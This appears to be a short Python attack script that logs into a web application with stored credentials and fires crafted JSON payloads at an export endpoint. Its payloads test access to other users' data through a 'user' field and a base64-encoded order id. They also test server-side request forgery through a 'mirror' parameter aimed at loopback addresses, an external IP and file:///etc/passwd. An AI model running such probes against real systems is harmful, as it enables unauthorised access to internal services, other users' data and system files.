from h import S, txt
import base64, json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def P(payload, path="/api/export"):
    st,hd,bd=s.req("POST",path,json.dumps(payload),{"Content-Type":"application/json"})
    print(st, json.dumps(payload)[:80], "=>", txt(bd)[:400])
P({"context": base64.b64encode(b"order:796069b7-8e61-4784-a304-fa2d2964efc2").decode()})
P({"range":{"start":"2026-01-01","end":"2026-12-31"}})
P({"range":"2026"})
P({"user":"yunbai"})
P({"mirror":"http://127.0.0.1:5000/"})
P({"mirror":"http://localhost:5000/"})
P({"mirror":"http://[::1]:5000/"})
P({"mirror":"http://110.42.47.164:32200/api/health"})
P({"mirror":"http://0.0.0.0:5000/"})
P({"mirror":"file:///etc/passwd"})
